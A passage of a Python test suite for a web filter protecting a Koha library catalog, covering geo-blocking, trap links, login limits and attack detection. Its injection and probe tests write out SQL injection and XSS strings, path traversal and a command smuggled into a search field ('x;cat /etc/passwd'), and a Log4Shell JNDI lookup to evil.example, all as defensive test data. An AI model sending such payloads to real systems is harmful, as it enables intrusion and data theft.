    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("switching the database on is accepted", s == 200, b[:200])
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.91")
    check("with it on, a blocked country is refused without Cloudflare", s == 403, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="198.51.100.92")
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("and other visitors get their country from it", s == 200 and any(e.get("country") == "US" for e in ev if e["ip"] == "198.51.100.92"), f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.113.93"})
    check("Cloudflare's own country wins over the database", s == 200, f"{s}")
    cfg["client_ip"]["country_db"] = False
    cfg["policy"]["block_countries"] = []; cfg["policy"]["check_countries"] = []
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    print("Countries blocked automatically")
    via = lambda cc, n: {"CF-IPCountry": cc, "CF-Connecting-IP": f"203.0.114.{n % 250 + 1}"}
    cfg["policy"]["country_auto_block"] = {"enabled": True, "requests": 50, "exempt": ["CN"]}
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("the country limit is accepted", s == 200, b[:160])
    for i in range(120):
        req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("US", i))
    for i in range(55):
        req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("RU", i))
        req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("CN", i))
    st = json.loads(admin("GET", "/api/v1/status")[2])
    auto = [a["cc"] for a in st["country_auto"]]
    check("a country over the daily limit is blocked", "RU" in auto, json.dumps(st["country_auto"]))
    check("the main reader country and exempt countries are not", "US" not in auto and "CN" not in auto and "US" in st["country_main"], f"{auto} {st['country_main']}")
    check("the 24-hour counts are reported", any(d["cc"] == "US" and d["requests"] >= 120 for d in st["country_day"]), json.dumps(st["country_day"])[:200])
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("RU", 7))
    check("and its visitors are refused", s == 403, f"{s}")
    cfg["policy"]["country_auto_block"]["enabled"] = False
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("RU", 8))
    check("switching the feature off keeps the block", s == 403, f"{s}")
    s, _, b = admin("DELETE", "/api/v1/country-blocks?cc=RU")
    check("until it is unblocked by hand", json.loads(b).get("removed") is True and req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("RU", 9))[0] == 200, b[:120])
    cfg["policy"]["country_auto_block"] = {"enabled": True, "requests": 10}
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("a limit under 50 is refused", s == 400 and "at least 50" in b, f"{s} {b[:120]}")
    cfg["policy"]["country_auto_block"] = {"enabled": False, "requests": 300}
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    print("Trap link, cloud networks, regions, browser headers")
    s, h, b = req("/cgi-bin/koha/opac-html.pl", ip="203.0.113.160")
    m = re.search(r'<a href="(/cgi-bin/koha/opac-archive-[0-9a-f]{10}\.pl)" rel="nofollow"[^>]*>archive</a></body>', b)
    check("catalog pages carry a hidden trap link before </body>", m is not None and h.get("Content-Length") == str(len(b.encode())), b[-300:])
    trap = m.group(1) if m else "/cgi-bin/koha/opac-archive-0000000000.pl"
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.160")
    check("other answers are not touched", '"path"' in b and "archive" not in b, b[:120])
    s, _, b = req(trap, ip="203.0.113.161", ua="Mozilla/5.0 (compatible; LinkWalker/2.0)")
    check("a crawler that follows the trap gets 404", s == 404, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.161")
    check("and is blocked", s == 403, f"{s}")
    ban = [x for x in json.loads(admin("GET", "/api/v1/bans")[2])["bans"] if x["net"] == "203.0.113.161/32"]
    check("with the trap named as the reason", ban and "trap" in ban[0]["reason"], json.dumps(ban))
    admin("DELETE", "/api/v1/bans?target=203.0.113.161")
    req(trap, ip="192.0.2.45"); req(trap, ip="203.0.113.162", ua="Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")
    bans = [x["net"] for x in json.loads(admin("GET", "/api/v1/bans")[2])["bans"]]
    check("the allow list and search engines are not blocked by the trap", "192.0.2.45/32" not in bans and "203.0.113.162/32" not in bans, str(bans))

    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.163", headers={"Sec-Fetch-Mode": None, "Accept-Language": None})
    check("a browser string without browser headers gets the check", s == 200 and "data-challenge" in b, f"{s} {b[:80]}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.164", headers={"Accept-Language": None})
    check("a missing language alone does not", s == 200 and "data-challenge" not in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/unapi?id=koha:biblionumber:1&format=mods", ip="203.0.113.165")
    check("unAPI needs the browser check", "data-challenge" in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-showmarc.pl?id=1", ip="203.0.113.165")
    check("so does the MARC view", "data-challenge" in b, f"{s}")
    for n, ua in enumerate(("python-requests/2.32", "Java/21.0.2", "libwww-perl/6.77")):
        s, _, b = req("/cgi-bin/koha/oai.pl?verb=Identify", ip=f"203.0.113.{167 + n}", ua=ua, accept="*/*")
        check(f"an OAI harvester called {ua} is not sent to the check", s == 200 and "data-challenge" not in b, f"{s}")
    codes = [req("/cgi-bin/koha/oai.pl?verb=Identify", ip="203.0.113.166", ua="OAI-Harvester/1.0", accept="text/xml")[0] for _ in range(45)]
    check("OAI harvesting is not checked but slowed", codes[0] == 200 and 429 in codes, str(codes))

    # Lookup tables, as the plugin would place them in the shared folder.
    def table(kind, rows, name):
        src = os.path.join(work, name + ".csv")
        open(src, "w").write("\n".join(rows * 1) + "\n")
        subprocess.check_call([BIN, "geo-build", "--kind", kind, "--input", src, "--output", os.path.join(SHARED, kind + ".bin")], stdout=subprocess.DEVNULL)
    filler = [f"10.{i // 256}.{i % 256}.0,10.{i // 256}.{i % 256}.255" for i in range(600)]
    table("asn", [f"{r},{7922 + (i % 2)},\"Filler, Inc.\"" for i, r in enumerate(filler)] + ["192.0.2.0,192.0.2.255,16509,Amazon", "203.0.120.0,203.0.120.255,16509,Amazon", "203.0.123.0,203.0.123.255,136787,PacketHub", "203.0.124.0,203.0.124.255,9009,M247"], "asn")
    table("city", [f"{r},NA,US,Filler,Town,0,0" for r in filler] + ["203.0.121.0,203.0.121.255,NA,US,Texas,Austin,0,0", "203.0.122.0,203.0.122.255,NA,US,Ohio,\"Columbus, OH\",0,0"], "city")
    admin("POST", "/api/v1/reload")
    st = json.loads(admin("GET", "/api/v1/status")[2])
    check("tables in the shared folder are picked up without a restart", st["geo"]["asn"]["ranges"] > 0 and st["geo"]["city"]["shared"] is True, json.dumps(st["geo"]))
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.120.9")
    check("a visitor from a cloud network gets the check", "data-challenge" in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.123.9")
    check("and so does one from a VPN service's network", "data-challenge" in b, f"{s}")
    (s, h, _), *_ = solve_challenge(b, "203.0.123.9")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.123.9", cookie=h.get("Set-Cookie", "").split(";")[0])
    check("who browses on after passing it", s == 200 and "data-challenge" not in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="192.0.2.45")
    check("the allow list wins over the cloud check", s == 200 and "data-challenge" not in b, f"{s}")
    req("/cgi-bin/koha/opac-main.pl", ip="203.0.124.9"); req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.172")
    tags = {e["ip"]: e.get("vpn") for e in json.loads(admin("GET", "/api/v1/events?since=0&limit=5000")[2])["events"]}
    check("the feed tags a VPN service's network as a VPN", tags.get("203.0.123.9") == {"sure": True, "network": "NordVPN"}, str(tags.get("203.0.123.9")))
    check("and a host VPNs rent from as a possible one", tags.get("203.0.124.9") == {"sure": False, "network": "M247"}, str(tags.get("203.0.124.9")))
    check("but not a plain cloud or an ordinary visitor", all(ip in tags and tags[ip] is None for ip in ("203.0.120.9", "203.0.113.172")), str(tags.get("203.0.120.9")))
    s, _, b = req("/api/v1/public/libraries", ip="203.0.120.9", accept="application/json")
    check("but not on API calls", "data-challenge" not in b and "challenge_required" not in b, b[:120])
    cfg["policy"]["cloud_check"] = {"enabled": True, "exempt_asns": [16509]}
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.120.9")
    check("an exempted network passes", "data-challenge" not in b, f"{s}")
    s, _, b = admin("GET", "/api/v1/regions?cc=us")
    check("region names are listed per country", json.loads(b)["regions"] == ["Filler", "Ohio", "Texas"], b[:200])
    cfg["policy"].update(block_regions=["US:Ohio"], check_regions=[], allow_regions=["US:Texas"], block_countries=["US"])
    cfg["client_ip"]["country_db"] = True
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("region lists are accepted", s == 200, b[:160])
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.122.9")
    check("a blocked region is refused", s == 403, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.121.9", headers={"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.121.9"})
    check("an always-allowed region gets through although its country is blocked", s == 200 and "data-challenge" not in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.113.170", "CF-Region": "Ohio"})
    check("Cloudflare's region header is used", s == 403, f"{s}")
    st = json.loads(admin("GET", "/api/v1/status")[2])
    check("requests per region are reported", any(r["region"] == "US:Ohio" for r in st["region_day"]), json.dumps(st["region_day"])[:200])
    req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "CA", "CF-Connecting-IP": "203.0.113.171", "CF-Region": "Ontario", "CF-IPCity": "Ottawa"})
    r = json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999&country=US")[2])["result"]
    check("the logs count visitors by region", any(x["key"] == "US:Ohio" for x in r["top_regions"]), json.dumps(r["top_regions"]))
    r = json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999&region=US:Ohio")[2])["result"]
    check("and by city", any(x["key"] == "US:Ohio:Columbus, OH" for x in r["top_cities"]), json.dumps(r["top_cities"]))
    r = json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999&city=" + urllib.parse.quote("CA:Ontario:Ottawa"))[2])["result"]
    check("and can be narrowed to one city (Cloudflare's city header)", r["total"] == 1 and r["events"][0]["city"] == "Ottawa" and r["events"][0]["region"] == "CA:Ontario", json.dumps(r["events"])[:300])
    r = json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999&region=US:Ohio")[2])["result"]
    check("or one region", r["total"] >= 1 and all(e.get("region") == "US:Ohio" for e in r["events"]), str(r["total"]))
    cfg["policy"].update(block_regions=["Ohio"])
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("a region without its country is refused in words", s == 400 and "US:Texas" in b, b[:160])
    # The rusk lockout: the US blocked, Texas set to "always check".
    cfg["policy"].update(block_regions=[], allow_regions=[], check_regions=["US:Texas"], block_countries=["US"])
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("a checked region inside a blocked country is accepted", s == 200, b[:160])
    tx = {"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.113.180", "CF-Region": "Texas"}
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=tx)
    check("a checked region beats its country's block: readers there get the check, not a refusal", s == 200 and "data-challenge" in b, f"{s}")
    check("the check page names an empty icon, so browsers don't ask for a favicon", '<link rel="icon" href="data:,">' in b)
    # A missing favicon arrives as Koha's error page; a check can't be shown there.
    missing = "/cgi-bin/koha/errors/404.pl"
    icon = {"Sec-Fetch-Dest": "image", "Sec-Fetch-Mode": "no-cors"}
    def tx_rows():
        return [(e["action"], e["path"]) for e in json.loads(admin("GET", "/api/v1/events?since=0&limit=5000")[2])["events"] if e["ip"] == "203.0.113.180"]
    s, _, b = req(missing, ip="173.245.48.10", headers={**tx, **icon}, accept="image/avif,image/webp,*/*")
    check("a missing favicon in a checked region gets a small 404 from Sentinel", s == 404 and b == "Not found", f"{s} {b[:80]}")
    check("and is logged as not found, not as a check", ("notfound", missing) in tx_rows() and ("challenge", missing) not in tx_rows(), str(tx_rows()))
    s, _, b = req(missing, ip="173.245.48.10", headers={**tx, "Sec-Fetch-Dest": "document"})
    check("opening the error page itself still gets the check", s == 200 and "data-challenge" in b, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-search.pl?q=x", ip="173.245.48.10", headers={**tx, **icon}, accept="image/avif,*/*")
    check("calling a catalog page an image does not get around the check", s == 403 and "challenge_required" in b, f"{s} {b[:80]}")
    s, _, b = req(missing, ip="173.245.48.10", headers={**tx, **icon}, method="POST", body="a=b", accept="image/avif,*/*")
    check("nor does posting to the error page", s == 403, f"{s} {b[:80]}")
    s, _, b = req("/api/v1/public/biblios/1", ip="173.245.48.10", headers=tx, accept="application/json")
    check("and the catalog's API keeps working for them", s != 403, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.113.181", "CF-Region": "Ohio"})
    check("the rest of the blocked country is still refused", s == 403, f"{s}")
    s, _, b = req(missing, ip="173.245.48.10", headers={"CF-IPCountry": "US", "CF-Connecting-IP": "203.0.113.181", "CF-Region": "Ohio", **icon}, accept="image/avif,*/*")
    check("also for a missing favicon", s == 403, f"{s}")
    # Most of today's traffic now comes from the US: blocking it outright is refused.
    for n in range(80):
        req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "US", "CF-Connecting-IP": f"203.0.122.{30 + n}", "CF-Region": "Ohio"})
    live = json.loads(admin("GET", "/api/v1/config")[2])
    live["policy"].update(block_countries=["US"], check_regions=[], allow_regions=[])
    s, _, b = admin("PUT", "/api/v1/config", live)
    check("blocking the country most readers come from is refused, with the reason", s == 400 and "Most of your readers come from US" in b, f"{s} {b[:200]}")
    live["policy"].update(block_countries=["US"], check_regions=["US:Ohio"])
    s, _, b = admin("PUT", "/api/v1/config", live)
    check("but allowed once its readers' regions are checked", s == 200, f"{s} {b[:200]}")
    live["policy"].update(block_countries=[], check_regions=[])
    s, _, b = admin("PUT", "/api/v1/config", live)
    s, _, b = admin("POST", "/api/v1/start-over")
    check("start over lifts every block", s == 200 and "countries" in json.loads(b), b[:160])
    cfg = json.loads(admin("GET", "/api/v1/config")[2])
    cfg["policy"].update(block_regions=[], allow_regions=[], check_regions=[], block_countries=[])
    cfg["client_ip"]["country_db"] = False
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")

    print("Cart and list pages")
    BIBS = "/".join(str(i) for i in range(1, 101)) + "/"
    BULK = [f"opac-basket.pl?bib_list={BIBS}&verbose=1", f"opac-downloadcart.pl?bib_list={BIBS}&format=iso2709", "opac-downloadshelf.pl?shelfnumber=1&format=iso2709"]
    for n, bulk in enumerate(BULK):
        name, ip = bulk.split("?")[0], f"198.51.102.{n + 1}"
        s, h, b = req("/cgi-bin/koha/" + bulk, ip=ip)
        check(f"{name} gets the check", s == 200 and "data-challenge" in b, f"{s} {b[:80]}")
        (s, h, _), *_ = solve_challenge(b, ip)
        check(f"{name}: solving it leads back to the same address", s == 303 and h.get("Location") == "/cgi-bin/koha/" + bulk, str(h))
        s, h, b = req("/cgi-bin/koha/" + bulk, cookie=cookie)
        check(f"{name}: a reader with a pass sees no check", s == 200 and json.loads(b)["path"] == "/opac/" + bulk, f"{s} {b[:80]}")
        got = [req("/cgi-bin/koha/" + bulk, ip=f"198.51.102.{n + 50}")[2] for _ in range(60)]
        check(f"{name}: 60 requests without a pass, none reach Koha", not any('"path"' in b for b in got))
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("and the catalog speed limit counts them", any(e["path"] == "/cgi-bin/koha/opac-basket.pl" and e["rule"] == "catalog" for e in ev), str({e["rule"] for e in ev if "basket" in e["path"]}))
    admin("POST", "/api/v1/attack", {"on": False})

    print("Other pages that show records")
    for n, page in enumerate(["opac-serial-issues.pl?biblionumber=1", "opac-imageviewer.pl?biblionumber=1", "opac-course-reserves.pl", "opac-course-details.pl?course_id=1", "opac-browser.pl", "opac-tags_subject.pl", "opac-overdrive-search.pl?q=dune"]):
        name = page.split("?")[0]
        s, h, b = req("/cgi-bin/koha/" + page, ip=f"198.51.103.{n + 1}")
        check(f"{name} gets the check", s == 200 and "data-challenge" in b, f"{s} {b[:80]}")
        s, h, b = req("/cgi-bin/koha/" + page, cookie=cookie)
        check(f"{name}: a reader with a pass sees no check", s == 200 and json.loads(b)["path"] == "/opac/" + page, f"{s} {b[:80]}")

    print("Login attempts")
    # These requests come faster than the automatic protection allows, and it asks everyone for the check.
    cfg["adaptive"]["enabled"] = False
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    admin("POST", "/api/v1/attack", {"on": False})
    FORM = {"Content-Type": "application/x-www-form-urlencoded"}
    def login(ip, page="opac-user.pl", body="op=cud-login&login_userid=ann&login_password=guess", **kw):
        s, h, b = req("/cgi-bin/koha/" + page, ip=ip, method="POST", body=body, headers={**FORM, **kw.pop("headers", {})}, **kw)
        return s, b, '"path"' in b
    got = [login("198.51.106.1") for _ in range(40)]
    check("ten attempts reach Koha, unchanged", all(r for *_, r in got[:10]) and json.loads(got[0][1])["body"] == "op=cud-login&login_userid=ann&login_password=guess", str([r for *_, r in got]))
    check("then the check is asked", not any(r for *_, r in got[11:]) and "data-challenge" in got[-1][1], got[-1][1][:80])
    mixed = [login("198.51.106.2", page=f"opac-{p}.pl")[2] for p in ("user", "main", "search", "reserve") * 5]
    check("attempts on other pages count together", not any(mixed[11:]), str(mixed))
    check("so does an older Koha's form", not any([login("198.51.106.3", body="userid=a&password=b")[2] for _ in range(20)][11:]))
    check("other forms are not counted", all(login("198.51.106.4", page="opac-memberentry.pl", body="borrower_userid=a&borrower_password=b")[2] for _ in range(30)))
    s, b, r = login("198.51.106.1", ua="curl/8.5", accept="*/*")
    check("a script is refused in JSON", s == 403 and not r and "challenge_required" in b, f"{s} {b[:80]}")
    (s, h, _), *_ = solve_challenge(got[-1][1], "198.51.106.1")
    lib = h["Set-Cookie"].split(";")[0]
    more = [login("198.51.106.1", cookie=lib) for _ in range(60)]
    check("a reader at the same address goes on after the check", sum(r for *_, r in more) in range(50, 53) and more[-1][0] == 429, str(sum(r for *_, r in more)))
    check("an address on the allow list is not limited", all(login("192.0.2.9")[2] for _ in range(20)))
    big = "note=" + "x" * 200000
    s, b, r = login("198.51.106.5", page="opac-suggestions.pl", body=big, cookie=None)
    s2, h2, b2 = req("/cgi-bin/koha/opac-user.pl", ip="198.51.106.5", method="POST", body=big, headers=FORM)
    check("a long form still arrives whole", s2 == 200 and json.loads(b2)["body"] == big, f"{s2} {len(b2)}")
    cfg["adaptive"]["enabled"] = True
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")

    print("Public API protection")
    ITEMS, REC = "/api/v1/app.pl/api/v1/public/items", "/api/v1/app.pl/api/v1/public/biblios/1"
    def api(path, ip="198.51.104.1", **kw):
        s, h, b = req(path, ip=ip, accept=kw.pop("accept", "application/json"), **kw)
        return s, h, b, '"path"' in b
    check("off by default: the API answers as before", api(ITEMS + "?_per_page=-1")[3] and api(REC)[3])
    def set_api(on, mode="enforce"):
        cfg["policy"]["public_api"] = {"enabled": on}; cfg["server"]["mode"] = mode
        json.dump(cfg, open(cfg_path, "w"))
        return admin("POST", "/api/v1/reload")[0]
    check("it can be switched on", set_api(True) == 200)
    for p in (ITEMS, REC, REC + "/items", ITEMS.replace("items", "%69tems")):
        s, h, b, reached = api(p, ua="curl/8.5", accept="*/*")
        check(f"{p[14:]} without a pass is refused in JSON", s == 403 and not reached and "json" in h.get("Content-Type", ""), f"{s} {b[:80]}")
    check("a reader with a pass can read them", api(ITEMS, ip="203.0.113.10", cookie=cookie)[3] and api(REC, ip="203.0.113.10", cookie=cookie)[3])
    s, h, b, reached = api(ITEMS + "?_per_page=-1", ip="203.0.113.10", cookie=cookie)
    check("but not everything at once", s == 403 and not reached, f"{s} {b[:80]}")
    check("the self-checkout barcode lookup needs no pass", api(ITEMS + "?_match=exact&external_id=39999000001")[3])
    check("other public calls are left alone", api(ITEMS.replace("items", "libraries"))[3] and api(ITEMS.replace("items", "patrons/3/checkouts"))[3])
    check("a program that signs in is left to Koha", api(ITEMS, headers={"Authorization": "Basic eDp5"})[3])
    check("an address on the allow list is let through", api(ITEMS + "?_per_page=-1", ip="192.0.2.9")[3])
    cfg["policy"]["apps"] = [{"name": "Discovery", "cidrs": ["198.51.105.0/24"]}]; set_api(True)
    check("so is a trusted application", api(ITEMS, ip="198.51.105.7")[3])
    set_api(True, "monitor")
    check("Watch only lets it through", api(ITEMS, ip="198.51.104.2")[3])
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("and logs it as public-api", any(e["rule"] == "public-api" and e["monitor"] and e["ip"] == "198.51.104.2" for e in ev))
    cfg["policy"].pop("apps"); set_api(False)
    check("switched off again, it answers as before", api(ITEMS)[3])
    cfg["policy"].pop("public_api")

    print("SQL injection and scripts")
    IP = "203.0.113.10"
    SQLI, XSS = "/cgi-bin/koha/opac-main.pl?id=" + urllib.parse.quote("1' OR '1'='1"), "/cgi-bin/koha/opac-main.pl?q=" + urllib.parse.quote("<script>alert(1)</script>")
    FORM = {"Content-Type": "application/x-www-form-urlencoded"}
    def set_inj(mode, server="enforce"):
        cfg["policy"]["injection"] = {"mode": mode}; cfg["server"]["mode"] = server
        json.dump(cfg, open(cfg_path, "w"))
        return admin("POST", "/api/v1/reload")[0]
    seq = lambda: max(e["seq"] for e in json.loads(admin("GET", "/api/v1/events?since=0&limit=5000")[2])["events"])
    def hits(since): return [e for e in json.loads(admin("GET", f"/api/v1/events?since={since}&limit=5000")[2])["events"] if e["rule"] in ("sql-injection", "xss")]
    cfg["policy"].pop("injection", None); json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    at = seq()
    a, b = req(SQLI, ip=IP, cookie=cookie), req(XSS, ip=IP, cookie=cookie)
    check("watched by default: both reach Koha", a[0] == b[0] == 200 and '"path"' in a[2] and '"path"' in b[2], f"{a[0]} {b[0]}")
    h = hits(at)
    check("and are logged once each under their own names, not enforced, with Koha's answer", sorted((e["rule"], e["action"], e["monitor"], e["status"]) for e in h) == [("sql-injection", "deny", True, 200), ("xss", "deny", True, 200)], str(h))
    found = lambda rule: [e["rule"] for e in json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999&action=%21notfound&rule=" + rule)[2])["result"]["events"]]
    check("the log can be searched for one or both", found("sql-injection") == ["sql-injection"] and found("xss") == ["xss"] and sorted(found("sql-injection,xss")) == ["sql-injection", "xss"], str(found("sql-injection,xss")))
    at = seq(); s, _, b = req(SEARCH + urllib.parse.quote("' or 1=1-- -"), ip="198.51.107.1")
    check("one that meets the browser check is still noted", "data-challenge" in b and [e["rule"] for e in hits(at)] == ["sql-injection"])
    check("it can be set to block", set_inj("block") == 200)
    at = seq()
    check("then both are refused, pass or not", all(req(u, ip=i, cookie=c)[0] == 403 for u in (SQLI, XSS) for i, c in ((IP, cookie), ("198.51.107.2", None))))
    check("and logged as enforced", len(hits(at)) == 4 and not any(e["monitor"] for e in hits(at)), str(hits(at)))
    for q in ('se,phr:"#3"', 'ti:"dune" and au:"herbert"', "O'Brien", "European Union Select Committee", "JavaScript: The Good Parts"):
        check(f"a search for {q} still works", '"path"' in req("/cgi-bin/koha/opac-search.pl?q=" + urllib.parse.quote(q), ip=IP, cookie=cookie)[2])
    post = lambda body, h=FORM, **kw: req("/cgi-bin/koha/opac-suggestions.pl", ip=IP, cookie=cookie, method="POST", body=body, headers=h, **kw)
    good = "title=Dune&note=" + urllib.parse.quote('Please buy "Dune" & more') + "&pad=" + "x" * 200000
    s, _, b = post(good)
    check("an ordinary long form arrives whole", s == 200 and json.loads(b)["body"] == good, f"{s}")
    at = seq()
    check("an attack in a form is refused, however much comes before it", post("pad=" + "x" * 200000 + "&note=%3Cscript%3E")[0] == 403)
    ev = hits(at)
    check("and what was typed is not logged", len(ev) == 1 and ev[0]["query"] == "" and "script" not in json.dumps(ev[0]), str(ev))
    check("so is one in a form sent in parts", post('--b\r\nContent-Disposition: form-data; name="t"\r\n\r\n<svg/onload=alert(1)>\r\n--b--\r\n', {"Content-Type": "multipart/form-data; boundary=b"})[0] == 403)
    check("the allow list is not looked at", req(XSS, ip="192.0.2.9")[0] == 200)
    keep = cfg["rules"]
    cfg["rules"] = [{"name": "my-page", "action": "allow", "path_prefix": ["/cgi-bin/koha/opac-main.pl"]}] + keep; set_inj("block")
    check("nor a page the library exempts with an allow rule", req(XSS, ip=IP)[0] == 200)
    cfg["rules"] = keep
    set_inj("block", "monitor")
    check("Watch only as a whole blocks nothing", req(XSS, ip=IP)[0] == 200)
    set_inj("off"); at = seq()
    check("off looks for nothing", req(XSS, ip=IP, cookie=cookie)[0] == 200 and not hits(at))
    cfg["policy"].pop("injection")

    print("Known-bad networks, exploit probes and staff addresses")
    mode = cfg["server"]["mode"]; before = json.loads(json.dumps(cfg))
    # Earlier tests set off a spike on a fast machine; it is not wanted here.
    cfg["adaptive"]["enabled"] = False; admin("POST", "/api/v1/attack", {"on": False})
    def use(**policy):
        """Saves like the plugin does; returns (status, {code: level})."""
        cfg["server"]["mode"] = policy.pop("mode", "enforce")
        cfg["policy"].update(policy)
        s, _, b = admin("PUT", "/api/v1/config", cfg)
        return s, {c["code"]: c["level"] for c in json.loads(b).get("checks", [])}
    def noted(since, rule): return [e for e in json.loads(admin("GET", f"/api/v1/events?since={since}&limit=5000")[2])["events"] if e["rule"] == rule]
    MAIN = "/cgi-bin/koha/opac-main.pl"
    BAD = "198.18.5.9"
    s, codes = use()
    check("both are off unless chosen", s == 200 and req(MAIN + "?x=../../../../etc/passwd", ip=IP)[0] == 200 and req(MAIN, ip=BAD)[0] == 200)
    s, codes = use(known_bad={"mode": "watch"})
    check("the report says when the list is missing", s == 200 and codes.get("no_list") == "warn", str(codes))
    open(os.path.join(SHARED, "known-bad.txt"), "w").write("# Spamhaus DROP\n198.18.5.0/24\n203.0.113.10/32\n")
    s, codes = use(known_bad={"mode": "watch"}); at = seq()
    st = json.loads(admin("GET", "/api/v1/status")[2])
    check("the list is picked up", st["known_bad"]["entries"] == 2 and st["known_bad"]["ready"] and "no_list" not in codes, str(st["known_bad"]))
    check("Watch only lets a listed address through and notes it", '"path"' in req(MAIN, ip=BAD)[2] and [e["monitor"] for e in noted(at, "known-bad")] == [True])
    use(known_bad={"mode": "check"})
    s, h, b = req(MAIN, ip=BAD)
    check("Check asks for the browser check on any page", "data-challenge" in b)
    (s, h, _), *_ = solve_challenge(b, BAD)
    check("and a pass gets in", '"path"' in req(MAIN, ip=BAD, cookie=h["Set-Cookie"].split(";")[0])[2])
    s, codes = use(known_bad={"mode": "block"})
    check("the report counts people the rule would have refused", codes.get("people_known_bad") == "warn", str(codes))
    check("Block refuses it, and nobody else", req(MAIN, ip=BAD)[0] == 403 and req(MAIN, ip="198.18.6.9")[0] == 200)
    cfg["policy"]["allow_cidrs"].append(BAD); use()
    check("the allow list wins", req(MAIN, ip=BAD)[0] == 200)
    cfg["policy"]["allow_cidrs"].pop(); use(known_bad={"mode": "off"})
    PROBES = [("/cgi-bin/koha/errors/404.pl", {"X-Sentinel-Request": "GET /.env HTTP/1.1"}), ("/cgi-bin/koha/errors/403.pl", {"X-Sentinel-Request": "GET /.git/config HTTP/1.1"}),
              (MAIN + "?p=" + urllib.parse.quote("../../../../etc/passwd"), {}), ("/cgi-bin/koha/opac-search.pl?q=" + urllib.parse.quote("x;cat /etc/passwd"), {}), (MAIN, {"User-Agent": "${jndi:ldap://evil.example/a}"})]
    s, codes = use(probes={"mode": "watch"}); at = seq()
    got = [req(p, ip=f"198.18.7.{i}", cookie=None, headers=h)[0] for i, (p, h) in enumerate(PROBES)]
    ev = noted(at, "exploit-probe")
    check("Watch only notes every probe and refuses none", 403 not in got and len(ev) == len(PROBES) and all(e["monitor"] for e in ev), f"{got} {ev}")
    check("a probe for a missing file is logged under the address asked for", {"/.env", "/.git/config"} <= {e["path"] for e in ev}, str([e["path"] for e in ev]))
    s, codes = use(probes={"mode": "block"}); at = seq()
    check("Block after watching is reported as such", codes.get("watched_probes") == "ok", str(codes))
    got = [req(p, ip=f"198.18.8.{i}", headers=h)[0] for i, (p, h) in enumerate(PROBES)]
    check("Block refuses the first try", got == [403] * len(PROBES), str(got))
    check("a missing cover or old link is still just not found", req("/cgi-bin/koha/errors/404.pl", ip="198.18.9.1", headers={"X-Sentinel-Request": "GET /covers/12.html HTTP/1.1"})[0] != 403)
    check("Koha never sees the extra header", "sentinel" not in req(MAIN, ip="198.18.9.2", headers={"X-Sentinel-Request": "GET / HTTP/1.1"})[2].lower())
